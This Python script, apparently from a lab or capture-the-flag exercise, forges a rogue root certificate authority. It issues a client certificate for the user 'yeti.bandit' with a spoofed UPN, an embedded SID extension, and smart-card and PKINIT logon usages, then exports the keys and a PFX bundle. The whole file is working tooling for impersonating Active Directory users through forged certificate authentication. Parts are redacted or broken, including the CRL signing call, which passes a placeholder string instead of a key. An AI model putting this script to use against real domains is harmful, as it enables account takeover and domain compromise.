import datetime
from cryptography import x509
from cryptography.x509.oid import NameOID, ExtendedKeyUsageOID, ObjectIdentifier
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives.serialization import pkcs12
from pyasn1.type.char import UTF8String
from pyasn1.codec.der import encoder as der_encoder


def _der_len(n):
    if n < 0x80:
        return bytes([n])
    b = n.to_bytes((n.bit_length() + 7) // 8, 'big')
    return bytes([0x80 | len(b)]) + b


def _tlv(tag, content):
    return bytes([tag]) + _der_len(len(content)) + content


def build_sid_ext_value(sid_str):
    oid_content = bytes.fromhex('2b060104018237190201')
    oid_tlv = _tlv(0x06, oid_content)
    octet = _tlv(0x04, sid_str.encode())
    explicit = _tlv(0xA0, octet)
    other_name = _tlv(0xA0, oid_tlv + explicit)
    return _tlv(0x30, other_name)

PRINCIPAL_NAME = ObjectIdentifier("1.3.6.1.4.1.311.20.2.3")
NTDS_CA_SECURITY_EXT = ObjectIdentifier("1.3.6.1.4.1.311.25.2")
OID_NTDS_OBJECTSID = "1.3.6.1.4.1.311.25.2.1"
UPN = "yeti.bandit@ransommit.summit"
SID_STR = "S-1-5-21-[redacted]"
CRL_URL = "http://192.168.140.31/crl/root2.crl"
AIA_URL = "http://192.168.140.31/crl/ca2.crt"

now = datetime.datetime.utcnow()

ca_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
ca_subject = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "SummitBridgeRoot2")])
ca_cert = (
    x509.CertificateBuilder()
    .subject_name(ca_subject)
    .issuer_name(ca_subject)
    .public_key(ca_key.public_key())
    .serial_number(x509.random_serial_number())
    .not_valid_before(datetime.datetime(2026, 1, 1))
    .not_valid_after(datetime.datetime(2036, 1, 1))
    .add_extension(x509.BasicConstraints(ca=True, path_length=None), critical=True)
    .add_extension(
        x509.KeyUsage(
            digital_signature=True, content_commitment=False, key_encipherment=False,
            data_encipherment=False, key_agreement=False, key_cert_sign=True,
            crl_sign=True, encipher_only=False, decipher_only=False,
        ),
        critical=True,
    )
    .add_extension(x509.SubjectKeyIdentifier.from_public_key(ca_key.public_key()), critical=False)
    .add_extension(x509.AuthorityKeyIdentifier.from_issuer_public_key(ca_key.public_key()), critical=False)
    .sign(ca_key, hashes.SHA256())
)

# CRL signed by the new CA
crl_builder = (
    x509.CertificateRevocationListBuilder()
    .issuer_name(ca_subject)
    .last_update(now - datetime.timedelta(minutes=5))
    .next_update(now + datetime.timedelta(days=180))
    .add_extension(x509.CRLNumber(1), critical=False)
    .add_extension(x509.AuthorityKeyIdentifier.from_issuer_public_key(ca_key.public_key()), critical=False)
)
crl = crl_builder.sign(private_key="[redacted]", algorithm=hashes.SHA256())

sid_ext_value = build_sid_ext_value(SID_STR)
sid_ext = x509.UnrecognizedExtension(NTDS_CA_SECURITY_EXT, sid_ext_value)
upn_der = der_encoder.encode(UTF8String(UPN.encode()))
san = x509.SubjectAlternativeName([x509.OtherName(PRINCIPAL_NAME, upn_der)])
cdp = x509.CRLDistributionPoints([
    x509.DistributionPoint(
        full_name=[x509.UniformResourceIdentifier(CRL_URL)],
        relative_name=None, reasons=None, crl_issuer=None,
    )
])
aia = x509.AuthorityInformationAccess([
    x509.AccessDescription(
        x509.oid.AuthorityInformationAccessOID.CA_ISSUERS,
        x509.UniformResourceIdentifier(AIA_URL),
    )
])

cli_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
cli_subject = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "yeti.bandit")])
cli_cert = (
    x509.CertificateBuilder()
    .subject_name(cli_subject)
    .issuer_name(ca_subject)
    .public_key(cli_key.public_key())
    .serial_number(x509.random_serial_number())
    .not_valid_before(datetime.datetime(2026, 1, 1))
    .not_valid_after(datetime.datetime(2032, 1, 1))
    .add_extension(x509.BasicConstraints(ca=False, path_length=None), critical=True)
    .add_extension(
        x509.KeyUsage(
            digital_signature=True, content_commitment=False, key_encipherment=True,
            data_encipherment=False, key_agreement=False, key_cert_sign=False,
            crl_sign=False, encipher_only=False, decipher_only=False,
        ),
        critical=True,
    )
    .add_extension(
        x509.ExtendedKeyUsage([
            ExtendedKeyUsageOID.CLIENT_AUTH,
            ObjectIdentifier("1.3.6.1.4.1.311.20.2.2"),
            ObjectIdentifier("1.3.6.1.5.2.3.4"),
        ]),
        critical=False,
    )
    .add_extension(san, critical=False)
    .add_extension(sid_ext, critical=False)
    .add_extension(cdp, critical=False)
    .add_extension(aia, critical=False)
    .add_extension(x509.SubjectKeyIdentifier.from_public_key(cli_key.public_key()), critical=False)
    .add_extension(x509.AuthorityKeyIdentifier.from_issuer_public_key(ca_key.public_key()), critical=False)
    .sign(ca_key, hashes.SHA256())
)

with open("ca2.pem", "wb") as f:
    f.write(ca_cert.public_bytes(serialization.Encoding.PEM))
with open("rogueca2.der", "wb") as f:
    f.write(ca_cert.public_bytes(serialization.Encoding.DER))
with open("ca2.key", "wb") as f:
    f.write(ca_key.private_bytes(
        serialization.Encoding.PEM,
        serialization.PrivateFormat.PKCS8,
        serialization.NoEncryption(),
    ))
with open("ca2.crt", "wb") as f:
    f.write(ca_cert.public_bytes(serialization.Encoding.PEM))
with open("root2.crl", "wb") as f:
    f.write(crl.public_bytes(serialization.Encoding.DER))
with open("root2.crl.pem", "wb") as f:
    f.write(crl.public_bytes(serialization.Encoding.PEM))
with open("yeti2.pem", "wb") as f:
    f.write(cli_cert.public_bytes(serialization.Encoding.PEM))
with open("yeti2.key", "wb") as f:
    f.write(cli_key.private_bytes(
        serialization.Encoding.PEM,
        serialization.PrivateFormat.TraditionalOpenSSL,
        serialization.NoEncryption(),
    ))
pfx = pkcs12.serialize_key_and_certificates(
    b"yeti2", cli_key, cli_cert, [ca_cert],
    serialization.BestAvailableEncryption(b"[redacted]"),
)
with open("yeti2.pfx", "wb") as f:
    f.write(pfx)

print("CA_SHA1:", ca_cert.fingerprint(hashes.SHA1()).hex())
print("CLI_SHA1:", cli_cert.fingerprint(hashes.SHA1()).hex())
print("CA_SERIAL:", hex(ca_cert.serial_number))
print("CRL_THIS:", crl.last_update_utc)
print("CRL_NEXT:", crl.next_update_utc)
print("CRL_DER_LEN:", len(crl.public_bytes(serialization.Encoding.DER)))
print("CA_DER_LEN:", len(ca_cert.public_bytes(serialization.Encoding.DER)))
